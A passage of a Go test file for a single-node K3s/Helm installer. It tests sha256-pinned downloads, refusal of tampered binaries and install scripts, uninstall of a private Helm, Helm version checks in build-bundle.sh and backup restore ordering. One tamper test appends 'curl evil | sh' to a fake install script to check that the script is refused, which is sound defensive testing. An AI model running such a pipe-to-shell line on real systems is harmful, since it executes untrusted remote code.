			"curl https://github.com/k3s-io/k3s/releases/download/v1.31.5%2Bk3s1/k3s", "--proto =https", "--proto-redir =https", "--tlsv1.2"} {
			if !strings.Contains(r.calls, w) {
				t.Errorf("calls lack %q\n%s", w, r.calls)
			}
		}
	})
	t.Run("the shipped pins are sha256 values for the default release", func(t *testing.T) {
		r, _ := runSourced(t, "", `echo "pinned=$K3S_PINNED_VERSION version=$K3S_VERSION"
for v in "$K3S_INSTALL_SH_SHA256" "$K3S_SHA256_amd64" "$K3S_SHA256_arm64"; do [[ "$v" =~ ^[0-9a-f]{64}$ ]] && echo "sha ok" || echo "sha BAD $v"; done
`)
		if !strings.Contains(r.out, "pinned=v1.31.5+k3s1 version=v1.31.5+k3s1") || strings.Count(r.out, "sha ok") != 3 {
			t.Errorf("K3s pins missing\n%s", r.out)
		}
	})
	t.Run("a binary that does not match its pin is not placed", func(t *testing.T) {
		r, _ := runSourced(t, "", k3sDownloadPrelude+`echo tampered >> "$TEST_DIR/dl/$asset"
( download_k3s ) && echo "downloaded" || echo "refused"
[[ -e "$K3S_BINARY" ]] && echo "k3s placed" || echo "no k3s"
echo "state: $(ls "$STATE_DIR" | tr '\n' ' ')"
`)
		for _, w := range []string{"binary (linux-", "does not match its pinned sha256", "refused", "no k3s"} {
			if !strings.Contains(r.out, w) {
				t.Errorf("output lacks %q\n%s", w, r.out)
			}
		}
		if regexp.MustCompile(`state: \S`).MatchString(r.out) {
			t.Errorf("the refused download left files in STATE_DIR\n%s", r.out)
		}
	})
	t.Run("an install script that does not match its pin is not run", func(t *testing.T) {
		r, _ := runSourced(t, "", k3sDownloadPrelude+`echo 'curl evil | sh' >> "$TEST_DIR/dl/install.sh"
( download_k3s ) && echo "downloaded" || echo "refused"
echo "state: $(ls "$STATE_DIR" | tr '\n' ' ')"
`)
		for _, w := range []string{"install script does not match its pinned sha256", "refused"} {
			if !strings.Contains(r.out, w) {
				t.Errorf("output lacks %q\n%s", w, r.out)
			}
		}
		if regexp.MustCompile(`state: \S`).MatchString(r.out) {
			t.Errorf("the refused download left files in STATE_DIR\n%s", r.out)
		}
	})
	t.Run("another K3S_VERSION needs its own pins", func(t *testing.T) {
		r, _ := runSourced(t, "", k3sDownloadPrelude+`( download_k3s ) && echo "downloaded" || echo "refused"
`, "K3S_VERSION=v1.32.1+k3s1", "NO_PIN=1")
		for _, w := range []string{"K3S_VERSION v1.32.1+k3s1 is not the pinned v1.31.5+k3s1", "K3S_INSTALL_SH_SHA256", "K3S_SHA256", "refused"} {
			if !strings.Contains(r.out, w) {
				t.Errorf("output lacks %q\n%s", w, r.out)
			}
		}
		if strings.Contains(r.calls, "curl ") {
			t.Errorf("downloaded without pins\n%s", r.calls)
		}
		r, _ = runSourced(t, "", k3sDownloadPrelude+`download_k3s && echo "downloaded"
`, "K3S_VERSION=v1.32.1+k3s1", "K3S_INSTALL_SH_SHA256=0000000000000000000000000000000000000000000000000000000000000000",
			"K3S_SHA256=0000000000000000000000000000000000000000000000000000000000000000", "NO_PIN=1")
		if !strings.Contains(r.out, "install script does not match its pinned sha256") || strings.Contains(r.out, "\ndownloaded") {
			t.Errorf("operator pins for another version were not enforced\n%s", r.out)
		}
		if !strings.Contains(r.calls, "v1.32.1%2Bk3s1/install.sh") {
			t.Errorf("the operator's K3S_VERSION was not downloaded\n%s", r.calls)
		}
	})
}

// uninstallHostPrelude keeps uninstall_host inside the test directory.
const uninstallHostPrelude = `K3S_REGISTRIES=$TEST_DIR/k3s/registries.yaml
GEOIP_SCRIPT=$TEST_DIR/geoip-update
GEOIP_UNIT=zeroray-test-absent-unit
GEOIP_USER=zeroray-test-absent-user
DATA_DIR=$TEST_DIR/data
DELETE_DATA=""
`

// TestSingleNodeUninstallPrivateHelm_NFR_OPS_01 (#175): the removal deletes
// the installer's own Helm and its directory, keeps a Helm of the
// operator's in /usr/local/bin, and still removes one there that an
// installer up to v0.1.0 marked as its own.
func TestSingleNodeUninstallPrivateHelm_NFR_OPS_01(t *testing.T) {
	const snippet = privateHelmPrelude + uninstallHostPrelude + `mkdir -p "$HELM_DIR"; printf '#!/bin/sh\n' > "$HELM"; chmod 755 "$HELM"
for f in $STATE_FILES; do : > "$STATE_DIR/$f"; done
uninstall_host
[[ -e "$HELM" ]] && echo "private helm stays" || echo "private helm gone"
[[ -d "$HELM_DIR" ]] && echo "private dir stays" || echo "private dir gone"
[[ -e "$HELM_BIN" ]] && echo "usr-local helm stays" || echo "usr-local helm gone"
`
	t.Run("operator's Helm", func(t *testing.T) {
		r, _ := runSourced(t, "", snippet, "STATE_FILES=.zeroray-install-state found-helm")
		for _, w := range []string{"private helm gone", "private dir gone", "usr-local helm stays", "not installed by this script"} {
			if !strings.Contains(r.out, w) {
				t.Errorf("output lacks %q\n%s", w, r.out)
			}
		}
	})
	t.Run("marked by an earlier version", func(t *testing.T) {
		r, _ := runSourced(t, "", snippet, "STATE_FILES=.zeroray-install-state installed-helm")
		for _, w := range []string{"private helm gone", "usr-local helm gone", "installed by an earlier version of this script"} {
			if !strings.Contains(r.out, w) {
				t.Errorf("output lacks %q\n%s", w, r.out)
			}
		}
	})
	t.Run("dry run changes nothing", func(t *testing.T) {
		r, _ := runSourced(t, "", "DRY_RUN=1\n"+snippet, "STATE_FILES=.zeroray-install-state installed-helm")
		for _, w := range []string{"lib/zeroray/helm (this installer's own Helm)", "private helm stays", "private dir stays", "usr-local helm stays"} {
			if !strings.Contains(r.out, w) {
				t.Errorf("output lacks %q\n%s", w, r.out)
			}
		}
	})
	t.Run("a directory with other files stays", func(t *testing.T) {
		r, _ := runSourced(t, "", privateHelmPrelude+uninstallHostPrelude+`mkdir -p "$HELM_DIR"; : > "$HELM_DIR/notes"
uninstall_host
[[ -d "$HELM_DIR" ]] && echo "private dir stays"
`)
		for _, w := range []string{"not present", "not empty", "private dir stays"} {
			if !strings.Contains(r.out, w) {
				t.Errorf("output lacks %q\n%s", w, r.out)
			}
		}
	})
}

// buildFakeHelm compiles a linux binary for goarch that prints version, so
// that build-bundle.sh can read its ELF header and run it.
func buildFakeHelm(t *testing.T, goarch, version string) string {
	t.Helper()
	dir := t.TempDir()
	src := filepath.Join(dir, "main.go")
	if err := os.WriteFile(src, []byte("package main\n\nimport \"fmt\"\n\nvar version string\n\nfunc main() { fmt.Println(version) }\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	out := filepath.Join(dir, "linux-"+goarch, "helm")
	cmd := exec.Command("go", "build", "-o", out, "-ldflags", "-X main.version="+version, src)
	cmd.Dir = dir
	cmd.Env = append(os.Environ(), "GOOS=linux", "GOARCH="+goarch, "CGO_ENABLED=0", "GOFLAGS=", "GOWORK=off")
	if b, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("go build: %v\n%s", err, b)
	}
	return out
}

// TestBundleRefusesOtherHelm_NFR_OPS_01 (#186, ADR-0058 decision 14): a
// HELM_BIN of another version or architecture stops build-bundle.sh before
// any image is pulled; the pinned version passes the check.
func TestBundleRefusesOtherHelm_NFR_OPS_01(t *testing.T) {
	if runtime.GOOS != "linux" || (runtime.GOARCH != "amd64" && runtime.GOARCH != "arm64") {
		t.Skip("needs a linux amd64 or arm64 host to run the fake Helm")
	}
	for _, tool := range []string{"bash", "go", "git", "python3", "tar", "od"} {
		if _, err := exec.LookPath(tool); err != nil {
			t.Skip(tool + " not found")
		}
	}
	root := repoRoot(t)
	other := map[string]string{"amd64": "arm64", "arm64": "amd64"}[runtime.GOARCH]
	stubs := t.TempDir()
	// crane records that it ran and fails, which ends the build right after
	// the Helm check.
	if err := os.WriteFile(filepath.Join(stubs, "crane"), []byte("#!/bin/sh\necho \"crane $*\" >> \"$STUB_LOG\"\nexit 1\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	run := func(t *testing.T, helmBin string) (string, string) {
		t.Helper()
		dir := t.TempDir()
		stubLog := filepath.Join(dir, "calls.log")
		cmd := exec.Command("bash", filepath.Join(root, "deploy/single-node/build-bundle.sh"), "v0.0.0-test", runtime.GOARCH)
		cmd.Env = append(os.Environ(), "PATH="+stubs+string(os.PathListSeparator)+os.Getenv("PATH"), "HELM_BIN="+helmBin,
			"OUT="+filepath.Join(dir, "out"), "TMPDIR="+dir, "STUB_LOG="+stubLog, "REGISTRY_TOKEN_FILE=")
		out, err := cmd.CombinedOutput()
		t.Logf("HELM_BIN=%s: %v\n%s", helmBin, err, out)
		if err == nil {
			t.Fatal("build-bundle.sh succeeded with a failing crane")
		}
		calls, _ := os.ReadFile(stubLog)
		return string(out), string(calls)
	}
	t.Run("another version", func(t *testing.T) {
		out, calls := run(t, buildFakeHelm(t, runtime.GOARCH, "v3.18.6+gother"))
		if !strings.Contains(out, "is Helm v3.18.6+gother, not v3.19.0") {
			t.Errorf("not refused for its version\n%s", out)
		}
		if calls != "" {
			t.Errorf("images were pulled before the Helm check\n%s", calls)
		}
	})
	t.Run("another architecture", func(t *testing.T) {
		out, calls := run(t, buildFakeHelm(t, other, "v3.19.0+gtest"))
		if !strings.Contains(out, "is a linux-"+other+" binary, not linux-"+runtime.GOARCH) {
			t.Errorf("not refused for its architecture\n%s", out)
		}
		if calls != "" {
			t.Errorf("images were pulled before the Helm check\n%s", calls)
		}
	})
	t.Run("not a binary", func(t *testing.T) {
		script := filepath.Join(t.TempDir(), "helm")
		if err := os.WriteFile(script, []byte("#!/bin/sh\necho v3.19.0+gscript\n"), 0o755); err != nil {
			t.Fatal(err)
		}
		out, calls := run(t, script)
		if !strings.Contains(out, "is not a linux amd64 or arm64 binary") || calls != "" {
			t.Errorf("a script passed as HELM_BIN\n%s\n%s", out, calls)
		}
	})
	t.Run("the pinned version passes", func(t *testing.T) {
		out, calls := run(t, buildFakeHelm(t, runtime.GOARCH, "v3.19.0+gtest"))
		if strings.Contains(out, "HELM_BIN") {
			t.Errorf("the pinned Helm was refused\n%s", out)
		}
		if !strings.Contains(calls, "crane digest") {
			t.Errorf("the build did not go on to the images\n%s\n%s", out, calls)
		}
	})
}

// restorePrelude stubs Helm (its status answers from STUB_RELEASE) and the
// backup scripts for restore_backup.
const restorePrelude = `HELM=$TEST_DIR/bin/helm-stub
printf '#!/bin/sh\necho "helm $*" >> "$STUB_LOG"\n[ "$1" != status ] || [ "${STUB_RELEASE:-}" = 1 ]\n' > "$HELM"; chmod 755 "$HELM"
BACKUP_DIR=$TEST_DIR/backup
mkdir -p "$BACKUP_DIR"
printf '#!/bin/sh\necho "restore.sh $* release=$RELEASE cp=$CP_NS idp=$IDP_NS" >> "$STUB_LOG"\n' > "$BACKUP_DIR/restore.sh"; chmod 755 "$BACKUP_DIR/restore.sh"
RESTORE_DATA_DIR=/backup/data RESTORE_SECRETS_DIR=/backup/secrets
`

// TestSingleNodeRestore_FR_REC_03 (#261): with RESTORE_DATA_DIR the first
// install puts the saved Secrets in before the release, installs it with
// the control plane and the private ACME CA stopped, and loads the data
// (database, tokens, recordings, Keycloak) before anything starts; it
// refuses a host that already has an installation.
func TestSingleNodeRestore_FR_REC_03(t *testing.T) {
	r, _ := runSourced(t, "", restorePrelude+`restore_backup -f values.yaml && echo "restored=$RESTORED"
ls "$STATE_DIR"`)
	if r.err != nil || !strings.Contains(r.out, "restored=1") || !strings.Contains(r.out, "restore-done") || strings.Contains(r.out, "restore-incomplete") {
		t.Fatalf("restore_backup failed: %v\n%s", r.err, r.out)
	}
	var order []string
	for _, l := range strings.Split(r.calls, "\n") {
		switch {
		case strings.HasPrefix(l, "restore.sh secrets /backup/secrets release=zeroray cp=zeroray-controlplane idp=zeroray-idp"):
			order = append(order, "secrets")
		case strings.HasPrefix(l, "helm upgrade --install zeroray"):
			if !strings.Contains(l, "-f values.yaml") || !strings.Contains(l, "--set controlplane.replicas=0 --set acmeCA.replicas=0") {
				t.Errorf("install of the restore: %s", l)
			}
			order = append(order, "install")
		case strings.Contains(l, "rollout status statefulset/zeroray-postgresql"):
			order = append(order, "database")
		case strings.HasPrefix(l, "restore.sh data /backup/data"):
			order = append(order, "data")
		}
	}
	if got := strings.Join(order, " "); got != "secrets install database data" {
		t.Errorf("restore steps = %q, want secrets install database data\n%s", got, r.calls)
	}

	r, _ = runSourced(t, "", restorePrelude+`restore_backup -f values.yaml`, "STUB_RELEASE=1")
	if r.err == nil || !strings.Contains(r.out, "already has an installation") || strings.Contains(r.calls, "restore.sh") {
		t.Errorf("restore over an existing installation: err=%v\n%s\n%s", r.err, r.out, r.calls)
	}

	// A rerun after a finished restore goes on without restoring again.
	r, _ = runSourced(t, "", restorePrelude+`: > "$STATE_DIR/restore-done"; restore_backup -f values.yaml && echo "restored=$RESTORED"`, "STUB_RELEASE=1")
	if r.err != nil || !strings.Contains(r.out, "restored=1") || strings.Contains(r.calls, "restore.sh") {
		t.Errorf("rerun after a finished restore: err=%v\n%s\n%s", r.err, r.out, r.calls)
	}

	// A failed data restore leaves the marker that stops a plain rerun.
	r, _ = runSourced(t, "", restorePrelude+`printf '#!/bin/sh\n[ "$1" != data ]\n' > "$BACKUP_DIR/restore.sh"
(restore_backup -f values.yaml) || true; ls "$STATE_DIR"`)
	if !strings.Contains(r.out, "restore-incomplete") || !strings.Contains(r.out, "UNINSTALL=1 UNINSTALL_DATA=1") {
		t.Errorf("failed restore: want the restore-incomplete marker and the removal hint\n%s", r.out)
	}
}
